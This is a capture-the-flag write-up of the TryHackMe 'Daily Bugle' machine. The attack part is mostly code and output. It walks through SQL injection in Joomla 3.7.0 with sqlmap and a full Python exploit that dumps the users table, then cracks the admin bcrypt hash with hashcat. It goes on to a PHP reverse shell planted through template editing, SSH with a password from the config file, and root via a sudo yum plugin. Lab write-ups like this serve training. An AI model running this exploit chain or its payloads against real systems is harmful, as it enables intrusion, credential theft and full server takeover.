+++
title = "Daily Bugle - Web-pentesting - tryhackme"
date = "2026-12-10"
author = "Silent Resistor"
+++

## 1. Intial Recon and Getting Foodhold.
- Nmap Scan: Web server running at 80, and MariaDb at 3306.
```bash
nmap -sC -A --reason 10.48.152.57
# PORT     STATE SERVICE REASON  VERSION
# 22/tcp   open  ssh     syn-ack OpenSSH 7.4 (protocol 2.0)
# | ssh-hostkey: 2048 68:ed:7b:19:7f:ed:14:e6:18:98:6d:c5:88:30:aa:e9 (RSA)
# |_256 5c:d6:82:da:b2:19:e3:37:99:fb:96:82:08:70:ee:9d (ECDSA)
# 25/tcp   open  smtp    syn-ack Postfix smtpd
# |_smtp-commands: dailybugle.localdomain, PIPELINING, SIZE 10240000, VRFY, ETRN, ENHANCEDSTATUSCODES, 8BITMIME, DSN, 
# 80/tcp   open  http    syn-ack Apache httpd 2.4.6 ((CentOS) PHP/5.6.40)
# |_http-generator: Joomla! - Open Source Content Management
# |_http-methods: No Allow or Public header in OPTIONS response (status code 200)
# | http-robots.txt: 15 disallowed entries 
# | /joomla/administrator/ /administrator/ /bin/ /cache/ 
# | /cli/ /components/ /includes/ /installation/ /language/ 
# |_/layouts/ /libraries/ /logs/ /modules/ /plugins/ /tmp/
# |_http-title: Home
# 3306/tcp open  mysql   syn-ack MySQL 5.5.64-MariaDB
# | mysql-info: Protocol: 10
# | Version: 5.5.64-MariaDB
# | Thread ID: 143
# | Some Capabilities: Long Passwords, Connect with DB, Compress, ODBC, Transactions, Secure Connection
# | Status: Autocommit
# |_Salt: hmlWN_uN
```

- Add the host name /etc/hosts: `echo 10.48.152.57 bugle.thm | sudo tee /etc/hosts`
- Nmap's http-robots.txt scan shows the path as `/administrator`, `/bin`, `/components` etc
- Making additional directory enumeration with dirsearch.
```bash
dirsearch -u http://bugle.thm -t 50 
# [00:55:27] 301 -  239B  - /administrator  ->  http://bugle.thm/administrator/
# [00:55:27] 200 -   31B  - /administrator/cache/
# [00:55:27] 200 -    2KB - /administrator/includes/
# [00:55:27] 301 -  244B  - /administrator/logs  ->  http://bugle.thm/administrator/logs/
# [00:55:27] 200 -    5KB - /administrator/index.php
# [00:55:29] 301 -  229B  - /bin  ->  http://bugle.thm/bin/
# [00:55:30] 301 -  231B  - /cache  ->  http://bugle.thm/cache/
# [00:55:30] 403 -  210B  - /cgi-bin/
# [00:55:31] 301 -  236B  - /components  ->  http://bugle.thm/components/
# [00:55:31] 200 -    0B  - /configuration.php
# [00:55:36] 200 -    3KB - /htaccess.txt
# [00:55:36] 301 -  232B  - /images  ->  http://bugle.thm/images/
# [00:55:37] 301 -  234B  - /includes  ->  http://bugle.thm/includes/
# [00:55:37] 404 -    3KB - /index.php/login/
# [00:55:38] 301 -  234B  - /language  ->  http://bugle.thm/language/
# [00:55:38] 200 -   31B  - /layouts/
# [00:55:38] 301 -  235B  - /libraries  ->  http://bugle.thm/libraries/
# [00:55:38] 200 -   18KB - /LICENSE.txt
# [00:55:39] 301 -  231B  - /media  ->  http://bugle.thm/media/
# [00:55:40] 301 -  233B  - /modules  ->  http://bugle.thm/modules/
# [00:55:43] 301 -  233B  - /plugins  ->  http://bugle.thm/plugins/
# [00:55:44] 200 -    4KB - /README.txt
# [00:55:45] 200 -  836B  - /robots.txt
# [00:55:48] 200 -   31B  - /templates/index.html
# [00:55:48] 301 -  235B  - /templates  ->  http://bugle.thm/templates/
# [00:55:48] 200 -    0B  - /templates/protostar/
# [00:55:48] 200 -    0B  - /templates/system/
# [00:55:49] 301 -  229B  - /tmp  ->  http://bugle.thm/tmp/
# [00:55:51] 200 -    2KB - /web.config.txt
```
- Upon inspecting, found nothing much except the /administrator dir where Jomla is hosted.
- Making another subdirectory enumeration
```bash
dirsearch -u http://bugle.thm/administrator/ -t 50
# [01:02:02] 301 -  245B  - /administrator/cache  ->  http://bugle.thm/administrator/cache/
# [01:02:04] 301 -  250B  - /administrator/components  ->  http://bugle.thm/administrator/components/
# [01:02:09] 301 -  244B  - /administrator/help  ->  http://bugle.thm/administrator/help/
# [01:02:10] 301 -  248B  - /administrator/includes  ->  http://bugle.thm/administrator/includes/
# [01:02:11] 301 -  248B  - /administrator/language  ->  http://bugle.thm/administrator/language/
# [01:02:12] 301 -  244B  - /administrator/logs  ->  http://bugle.thm/administrator/logs/
# [01:02:13] 301 -  247B  - /administrator/modules  ->  http://bugle.thm/administrator/modules/
# [01:02:21] 301 -  249B  - /administrator/templates  ->  http://bugle.thm/administrator/templates/
# [01:02:21] 200 -    0B  - /administrator/templates/system/
```
- Upon searching through all the directories, at http://bugle.thm/administrator/language/en-GB/install.xml, found the version of Joomle: 3.7.0.
- Without making much of delay, i searched for exploits for this version.
```bash
searchsploit joomle 3.7.0
# Joomla! 3.7.0 - 'com_fields' SQL Injection           | php/webapps/42033.txt
# Joomla! Component Easydiscuss < 4.0.21 - Cross-Site  | php/webapps/43488.txt
```
- Looking at following references, i understand there is sqli vulnerabiity in Joomla 3.7.0.
    - https://blog.sucuri.net/2017/05/sql-injection-vulnerability-joomla-3-7.html
    - https://www.exploit-db.com/exploits/42033
    - Joomla's com_fields component possibly get us access to few of view on administrative side components with the url parameters being set as `option=com_filed?view=fields&layout=model`. Please see the referce here.
    - Parameter `list.fullordering` is directly populated from user input and direcly placd in the sql query without the sanitisation.

- This lead us to sql injectioin with the url parameter `list[fullordering]=exploit_query`.
```php
<!-- https://github.com/joomla/joomla-cms/blob/3.7.0/administrator/components/com_fields/models/fields.php#L305C1-L316C17 -->
$listOrdering = $this->getState('list.fullordering', 'a.ordering');
$orderDirn    = '';
if (empty($listOrdering))
{
    $listOrdering  = $this->state->get('list.ordering', 'a.ordering');
    $orderDirn     = $this->state->get('list.direction', 'DESC');
}
<!-- sql query - ORDER BY -->
$query->order($db->escape($listOrdering) . ' ' . $db->escape($orderDirn));		
return $query;
```
- Possible injection as stated in above rereferences:
    - `http://bugle.thm/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml%27`
    ![sqli1](/resources_posts/dailybugle/sqli1.png)
- trying the same with the sqlmap..
```bash
# list the dbs.
sqlmap -u "http://bugle.thm/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml%27" --risk=3 --level=5 --random-agent -p list[fullordering] --dbs
# Vulnerable parameters
# Parameter: list[fullordering] (GET)
#     Type: error-based
#     Title: MySQL >= 5.0 error-based - Parameter replace (FLOOR)
#     Payload: option=com_fields&view=fields&layout=modal&list[fullordering]=(SELECT 1037 FROM(SELECT COUNT(*),CONCAT(0x71706a6271,(SELECT (ELT(1037=1037,1))),0x71707a6271,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)

#     Type: time-based blind
#     Title: MySQL >= 5.0.12 time-based blind - Parameter replace (substraction)
#     Payload: option=com_fields&view=fields&layout=modal&list[fullordering]=(SELECT 2716 FROM (SELECT(SLEEP(5)))srgf)
# [*] information_schema
# [*] joomla
# [*] mysql
# [*] performance_schema
# [*] test


# dump the username, and passwords
sqlmap -u "http://bugle.thm/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml%27" --risk=3 --level=5 --random-agent  -p list[fullordering] -D information_schema --tables
sqlmap -u "http://bugle.thm/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml%27" --risk=3 --level=5 --random-agent  -p list[fullordering] -D mysql -T user -C Password,User --dump
```

- Trying the same now with the python scripts.
- Fortunately i found a script someone already wrote at 
```python
'''
Juergen Jakubowski
SNO...@data-klo.mcnet.de
EXPLOIT BY ztrxwzy.
INSPIRED BY THE POC FROM Baptiste Contreras.
'''

import argparse
import math
import re

import requests

BASE_PARAMS = {
    "option": "com_fields",
    "view": "fields",
    "layout": "modal",
    "list[fullordering]": "sqli",
}

DEFAULT_SEPARATOR = " ||| "
CHUNK_SIZE = 31
REQUEST_TIMEOUT = 20
USER_AGENT = "Mozilla/5.0 (compatible; CVE-2017-8917-Helper/1.0)"
RETRY_COUNT = 2

COLOR_RESET = "\033[0m"
COLOR_GREEN = "\033[32m"
COLOR_RED = "\033[31m"
COLOR_YELLOW = "\033[33m"

def paint(text, color):
    if not color:
        return text
    return f"{color}{text}{COLOR_RESET}"

def debug(message, enabled):
    if enabled:
        output(message)

def extract_sql_columns(sql):
    return extract_between(sql, "SELECT", ["FROM"])


def extract_sql_from(sql):
    return extract_between(sql, "FROM")


def concat_columns(columns, separator):
    joiner = ", {0},".format(encode_sql_string(separator))
    return f"concat({joiner.join(columns)})"


def center_text(text, width):
    padding_end = int((math.floor(width / 2) - 1) - ((len(text) + 1) / 2))
    padding_start = int(math.floor(width / 2) - (len(text) / 2))
    return "|" + " " * padding_start + text + " " * padding_end + "|"


def print_column(rows, column_name, width):
    output("-" * width)
    output(center_text(column_name, width))
    output("-" * width)
    for row in rows:
        output(center_text(row, width))
    output("-" * width)


def print_chunks(chunks, columns_name, total_rows, width):
    output("-" * width)
    output(columns_name)
    output("-" * width)
    for row in range(total_rows):
        current_full_chunk = ""
        for chunk in chunks:
            current_full_chunk += chunk[row]
        output(current_full_chunk)
    output("-" * width)


def columns_length(columns):
    return " + ".join(f"MAX(LENGTH({column}))" for column in columns)

def dump_table(session, base_url, token, table, columns, debug_enabled):
    output(f"SELECT ({', '.join(columns)}) FROM {table}")
    
    # calculating the maximum size of rows in the table
    # UpdateXML() has a major limitation in MariaDB and MySQL: the XPath syntax error message cuts off any output longer than 32 characters
    # MAX(LENGTH(column)): Finds the longest value stored in each column across all users in #__users 
    # Adding (+) them together: Computes the absolute worst-case total length of a concatenated row
    # We can safely split the size into 32 bit chunks.

    # UpdateXML(2, concat(0x3a, (SELECT MAX(LENGTH(id)) + MAX(LENGTH(name)) + MAX(LENGTH(username)) + MAX(LENGTH(email)) + MAX(LENGTH(password)) + MAX(LENGTH(block)) + MAX(LENGTH(sendEmail)) + MAX(LENGTH(registerDate)) + MAX(LENGTH(lastvisitDate)) + MAX(LENGTH(activation)) + MAX(LENGTH(params)) + MAX(LENGTH(lastResetTime)) + MAX(LENGTH(resetCount)) + MAX(LENGTH(otpKey)) + MAX(LENGTH(otep)) + MAX(LENGTH(requireReset)) FROM #__users), 0x3a), 1)
    size = sql_value(
        session,
        base_url,
        token,
        f"SELECT {columns_length(columns)} FROM {table}",
        debug_enabled,
    )
    total_size = int(size) + (len(columns) - 1) * len(DEFAULT_SEPARATOR)
    debug(f"Total size to print: {total_size}", debug_enabled)

    # cancat(id, |||, name, |||,  username, |||, email ,|||, password, |||, ... )
    concatenated = concat_columns(columns, DEFAULT_SEPARATOR)

    # Getting total number of rows in the table..
    total_rows = count_rows(session, base_url, token, table, debug_enabled)
    debug(f"Rows to dump: {total_rows}", debug_enabled)

    chunks = []
    start = 0
    while start < total_size:
        end = min(start + CHUNK_SIZE, total_size)
        if start == 0:
            # UpdateXML(2, concat(0x3a, (SELECT SUBSTRING(concat(id, |||, name, |||, username, |||, passowrd, ...,||| requireReset) FROM 1 FOR $(end-1)) FROM #__users LIMIT 1 OFFSET 0), 0x3a), 1)
            sql = (
                "SELECT SUBSTRING({0} FROM 1 FOR {1}) FROM {2}"
                .format(concatenated, str(end - 1), table)
            )
        else:
            sql = (
                "SELECT SUBSTRING({0} FROM {1} FOR {2}) FROM {3}"
                .format(concatenated, str(start), str(end), table)
            )
        chunks.append(sql_rows(session, base_url, token, sql, total_rows, debug_enabled))
        start = end
    print_chunks(chunks, ", ".join(columns), total_rows, 128)


def sql_rows(session, base_url, token, sql, total_rows, debug_enabled):
    debug(f"Querying {total_rows} rows for {sql}", debug_enabled)
    rows = []
    for idx in range(total_rows):
        # replace $idx with number.
        # UpdateXML(2, concat(0x3a, (SELECT table_name FROM information_schema.tables WHERE table_schema = concat(CHAR(CONV(01101010, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101101, 2, 10)),CHAR(CONV(01101100, 2, 10)),CHAR(CONV(01100001, 2, 10))) LIMIT 1 OFFSET $idx), 0x3a), 1)
        # XPATH syntax error: ':#__assets:'
        rows.append(sql_value(session, base_url, token, f"{sql} LIMIT 1 OFFSET {idx}", debug_enabled))
    return rows


def count_rows(session, base_url, token, from_clause, debug_enabled):
    # UpdateXML(2, concat(0x3a, (SELECT COUNT(*) FROM  information_schema.tables WHERE table_schema = concat(CHAR(CONV(01101010, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101101, 2, 10)),CHAR(CONV(01101100, 2, 10)),CHAR(CONV(01100001, 2, 10)))), 0x3a), 1)
    # XPATH syntax error: ':72:' 
    count = sql_value(session, base_url, token, f"SELECT COUNT(*) FROM {from_clause}", debug_enabled)
    return int(count)


def sql_list(session, base_url, token, sql, debug_enabled):
    # lets say
    # sql = SELECT table_name FROM information_schema.tables WHERE table_schema = concat(CHAR(CONV(01101010, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101101, 2, 10)),CHAR(CONV(01101100, 2, 10)),CHAR(CONV(01100001, 2, 10)))

    debug(f"Querying all rows for {sql}", debug_enabled)
    columns = extract_sql_columns(sql).strip()
    # columns = table_name
    from_clause = extract_sql_from(sql)
    # from_clause = information_schema.tables WHERE table_schema = concat(CHAR(CONV(01101010, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101101, 2, 10)),CHAR(CONV(01101100, 2, 10)),CHAR(CONV(01100001, 2, 10)))
    
    # counting the number of rows.
    total_rows = count_rows(session, base_url, token, from_clause, debug_enabled)

    # getting all the table names from joomla db.
    rows = sql_rows(session, base_url, token, sql, total_rows, debug_enabled)
    print_column(rows, columns, 64)
    return rows

def encode_sql_string(value):
    # ord(char) -> converting char to ascii
    # format(ord(char), "08b") --> converting 8 digit binary padded with 0.
    tokens = ",".join(
        "CHAR(CONV({0}, 2, 10))".format(format(ord(char), "08b"))
        for char in value
    )
    return f"concat({tokens})"

def extract_between(raw, start, ends=None):
    start_index = raw.find(start) + len(start)
    if ends is None:
        return raw[start_index:]
    for end in ends:
        end_index = raw.find(end, start_index)
        if end_index != -1:
            return raw[start_index:end_index]
    raise ValueError(
        "End not found during extract {0} -> {1} from {2}".format(
            start,
            ", ".join(ends),
            raw,
        )
    )

def extract_value_from_title(title):
    return extract_between(title, "#039;:", [":&#039", "&#039"])

def sql_value(session, base_url, token, sql, debug_enabled):
    title = request_title(session, base_url, build_params(sql, token), debug_enabled)
    return extract_value_from_title(title)

def extract_title(html):
    start = html.find("<title>") + len("<title>")
    end = html.find("</title>", start)
    return html[start:end].strip()

def request_title(session, url, params, debug_enabled):
    last_error = None
    for attempt in range(RETRY_COUNT + 1):
        try:
            response = session.get(url, params=params, timeout=REQUEST_TIMEOUT)
            if response.status_code >= 400:
                debug(
                    f"Non-OK response during SQLi probe: {response.status_code} {response.reason}",
                    debug_enabled,
                )
            title = extract_title(response.text)
            debug(f"Parsed title: {title}", debug_enabled)
            return title
        except requests.exceptions.ReadTimeout as error:
            last_error = error
            debug(f"Timeout on attempt {attempt + 1}/{RETRY_COUNT + 1}", debug_enabled)
    raise SystemExit(f"Timeout while connecting to {url}: {last_error}")

def wrap_payload(sql):
    return f"UpdateXML(2, concat(0x3a, ({sql}), 0x3a), 1)"

def build_params(sqli, token):
    params = dict(BASE_PARAMS)
    params["list[fullordering]"] = wrap_payload(sqli)
    params[token] = "1"
    return params

def fetch_token(session, login_url, base_url, debug_enabled):
    last_error = None
    for attempt in range(RETRY_COUNT + 1):
        try:
            response = session.get(login_url, timeout=REQUEST_TIMEOUT)
            if response.status_code >= 400:
                debug(
                    f"Non-OK response when fetching token: {response.status_code} {response.reason}",
                    debug_enabled,
                )
            input_tags = re.findall(r"<input\s+.*?>", response.text)
            hidden_inputs = [tag for tag in input_tags if 'type="hidden"' in tag and 'value="1"' in tag]
            if not hidden_inputs:
                raise ValueError("CSRF token input not found on login page.")
            token_input = hidden_inputs[0]
            match = re.search(r'name="([^"]+)"', token_input)
            if not match:
                raise ValueError("Token input missing name attribute.")
            token_value = match.group(1)
            output(f"CSRF token : {token_value}", color=COLOR_GREEN)
            return token_value
        except requests.exceptions.ReadTimeout as error:
            last_error = error
            debug(f"Timeout on attempt {attempt + 1}/{RETRY_COUNT + 1}", debug_enabled)
    raise SystemExit(f"Timeout while fetching token from {base_url}: {last_error}")

def build_login_url(base_url):
    return f"{base_url}/component/users/?view=login"

def run_exploit(host, debug_enabled):
    base_url = build_base_url(host)
    login_url = build_login_url(base_url)
    session = requests.Session()
    session.headers.update({"User-Agent": USER_AGENT})

    token = fetch_token(session, login_url, base_url, debug_enabled)
    probe = "40 + 2"

    # sql query: UpdateXML(2, concat(0x3a, (40 + 2), 0x3a), 1)
    # Checking if base url is vulnerable to SQLi
    # if concat expression evaluates to :42: in the response. yes, its vulnerable.
    # concat(0x3a, (40 + 2), 0x3a) --> :42:
    # urlencode: printf "UpdateXML(2, concat(0x3a, (40 + 2), 0x3a), 1)" | jq -sRr @uri
    # http://bugle.thm/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=UpdateXML%282%2C%20concat%280x3a%2C%20%2840%20%2B%202%29%2C%200x3a%29%2C%201%29
    # XPATH syntax error: ':42:' 
    title = request_title(session, base_url, build_params(probe, token), debug_enabled)
    if "42" not in title:
        output(f"{base_url} is NOT vulnerable to SQLi", color=COLOR_YELLOW)
        return
    output(f"{base_url} is vulnerable to SQLi", color=COLOR_RED)

    # Version of DB Engine, with below query.
    # UpdateXML(2, concat(0x3a, (SELECT VERSION()), 0x3a), 1)
    # http://bugle.thm/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=UpdateXML(2%2C%20concat(0x3a%2C%20(SELECT%20VERSION())%2C%200x3a)%2C%201)
    # XPATH syntax error: ':5.5.64-MariaDB:' 
    version = sql_value(session, base_url, token, "SELECT VERSION()", debug_enabled)
    output(f"Database version detected : {version}", color=COLOR_GREEN)

    # Getting current DB
    # UpdateXML(2, concat(0x3a, (DATABASE()), 0x3a), 1)
    # XPATH syntax error: ':joomla:' 
    database = sql_value(session, base_url, token, "DATABASE()", debug_enabled)
    output(f"Current database : {database}")

    output(f"Tables in database {database}")

    # Practising.
    # j,o,o,m,l,a 
    # 106, 111, 111, 109, 108, 97 - Ascii.
    # '01101010', '01101111', '01101111', '01101101', '01101100', '01100001' - binary:08b

    
    # SELECT table_name FROM information_schema.tables WHERE table_schema = 'joomla'
    # we could have done this, but PHP applications often used automatic quote escaping (like PHP's magic_quotes_gpc or addslashes()).
    # 'joomla', might be turned the single quotes into \'joomla\', breaking the syntax, stopping the attack.
    # By using CHAR(...) and CONV(...), the payload contains zero quotation marks.
    # MariaDB evaluate: 
    #    CONV(01101010, 2, 10)  --> 106 --> convertng binary(2) to decimal(ascii)
    #    CHAR(CONV(01101010, 2, 10) --> 'j' --> ascii to character.

    # so, below statement equivalent to the 'joomla'
    # concat(CHAR(CONV(01101010, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101101, 2, 10)),CHAR(CONV(01101100, 2, 10)),CHAR(CONV(01100001, 2, 10)))
    encoded_sql_database = encode_sql_string(database)


 
    # SELECT table_name FROM information_schema.tables WHERE table_schema = concat(CHAR(CONV(01101010, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101111, 2, 10)),CHAR(CONV(01101101, 2, 10)),CHAR(CONV(01101100, 2, 10)),CHAR(CONV(01100001, 2, 10)))
    tables_sql = (
        "SELECT table_name FROM information_schema.tables "
        f"WHERE table_schema = {encoded_sql_database}"
    )
    # dump all the table names from 'joomla' db.
    sql_list(session, base_url, token, tables_sql, debug_enabled)

    output("")
    output("")
    output("Columns in table users")

    #concat(CHAR(CONV(00100101, 2, 10)),CHAR(CONV(01110101, 2, 10)),CHAR(CONV(01110011, 2, 10)),CHAR(CONV(01100101, 2, 10)),CHAR(CONV(01110010, 2, 10)),CHAR(CONV(01110011, 2, 10)))
    encoded_sql_users = encode_sql_string('%' + 'users')

    #SELECT column_name FROM information_schema.columns WHERE table_name LIKE concat(CHAR(CONV(00100101, 2, 10)),CHAR(CONV(01110101, 2, 10)),CHAR(CONV(01110011, 2, 10)),CHAR(CONV(01100101, 2, 10)),CHAR(CONV(01110010, 2, 10)),CHAR(CONV(01110011, 2, 10)))
    columns_sql = (
        "SELECT column_name FROM information_schema.columns "
        f"WHERE table_name LIKE {encoded_sql_users}"
    )

    # listing the columns in the table "#__users"
    # UpdateXML(2, concat(0x3a, (SELECT column_name FROM information_schema.columns WHERE table_name LIKE concat(CHAR(CONV(00100101, 2, 10)),CHAR(CONV(01110101, 2, 10)),CHAR(CONV(01110011, 2, 10)),CHAR(CONV(01100101, 2, 10)),CHAR(CONV(01110010, 2, 10)),CHAR(CONV(01110011, 2, 10))) LIMIT 1 OFFSET $column_num), 0x3a), 1)
    columns = sql_list(session, base_url, token, columns_sql, debug_enabled)
    output("")
    output("")


    dump_table(session, base_url, token, "#__users", columns, debug_enabled)

def output(message, color=None):
    print(f"[888] {paint(message, color)}")

def build_base_url(host, port):
    return f"http://{host}:{port}/index.php"

def parse_args():
    parser = argparse.ArgumentParser(
        description="PoC CVE-2017-8917 Joomla (simple, for labs/CTF)",
    )
    parser.add_argument("--host", required=True, help="Target host/IP")
    parser.add_argument("--port", required=True, help="Target port")
    parser.add_argument("--debug", action="store_true", default=False, help="Show debug output")
    return parser.parse_args()

def main():
    args = parse_args()
    base_url = build_base_url(args.host, args.port)
    output(f"Target : {base_url}", color=COLOR_GREEN)
    run_exploit(args.host, args.debug)


if __name__ == "__main__":
    main()
```

- Above script dump the table: joomla-->#_users, which contain the password hashes.
```bash
python3 exploit.py --host bugle.thm --port 80 --debug
# id, name, username, email, password, block, sendEmail, registerDate, lastvisitDate, activation, params, lastResetTime, resetCount, otpKey, otep, requireReset
# --------------------------------------------------------------------------------------------------------------------------------
# 811 ||| Super User ||| jonah ||| jonah@tryhackme.com ||| $2y$10$0veO/JSFh4389Lluc4Xya.dfy2MF.bZhz0jVMw.V.d3p12kBtZutm ||| 0 ||| 1 ||| 2019-12-14 20:43:49 ||| 2019-12-15 23:58:06 ||| 0 |||  ||| 0000-00-00 00:00:00 ||| 0 |||  |||  ||| 0


# dumped hash "$2y$10$0veO/JSFh4389Lluc4Xya.dfy2MF.bZhz0jVMw.V.d3p12kBtZutm"  is a bcrypt hash, where
# "$2y$: algorithm identifier, 2y -> represents the bcrypt hash
# "10$": cost factor, means hashing algorighm ran 2^10 iterations to generate the hash.
# "0veO/JSFh4389Lluc4Xya": Salt.
# "dfy2MF.bZhz0jVMw.V.d3p12kBtZutm": password hash.

# this can be reversed by hashcat, possibly.
# search for mode in hashcat that suits above bcrypt
hashcat --hash-info 
hashcat -a 0 -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
# spiderman123
```

- With cracked passowrd and username `jonah:spiderman123`, log into the joomla as admin.
- Upon looking at another vulnerability *Component Easydiscuss < 4.0.21 - Cross-Site*, possibly we can gain the intial access.
- Now Navigate to `Extensions --> Templetes --> Templetes`.
- Click on one of the templete and edit the `index.php` file.
- Replace entire content of the index.php with [reverse shell script](https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php), and save it.
- Start your listener, and click on the Templete Preview option to the shell on your listener.


## 2. Priv Esc.
- We just got the intial foothold on the target server.
```bash
# lets start priv esc. by stabilizing the shell
python -c "import pty; pty.spawn('/bin/bash)"
export TERM=xterm

# upon looking at the /var/www/html/configuration.php
cat /var/www/html/configuration.php | grep -i "password"
#     public $password = 'nv5uz9r3ZEDzVjNu';

ls -la /home
# drwx------.  2 jjameson jjameson  99 Dec 15  2019 jjameson

# lets  have a try with this combination
ssh jjameson@bugle.thm #nv5uz9r3ZEDzVjNu

# hope you got inside jjameson
# Now upon looking the user capabilities on sudo..
sudo -l 
# User jjameson may run the following commands on dailybugle:
#     (ALL) NOPASSWD: /usr/bin/yum

# we are good to use the yum with the sudo.
# upon checking the yum vulnerability at the `https://gtfobins.org/gtfobins/yum/#inherit`

cat >/tmp/x<<EOF
[main]
plugins=1
pluginpath=/tmp/
pluginconfpath=/tmp/
EOF

cat >/tmp/y.conf<<EOF
[main]
enabled=1
EOF

cat >/tmp/y.py<<EOF
import yum,os
from yum.plugins import TYPE_CORE, TYPE_INTERACTIVE
requires_api_version='2.1'
plugin_type = (TYPE_CORE, TYPE_INTERACTIVE)
def init_hook(conduit):
    os.system("/bin/bash")
EOF

# this will get us the root.
sudo LC_ALL=C  yum -c /tmp/x --enableplugin=y

id
# uid=0(root) gid=0(root) groups=0(root)

# get the flags.
cat /home/jjameson/user.txt
cat root.txt
```







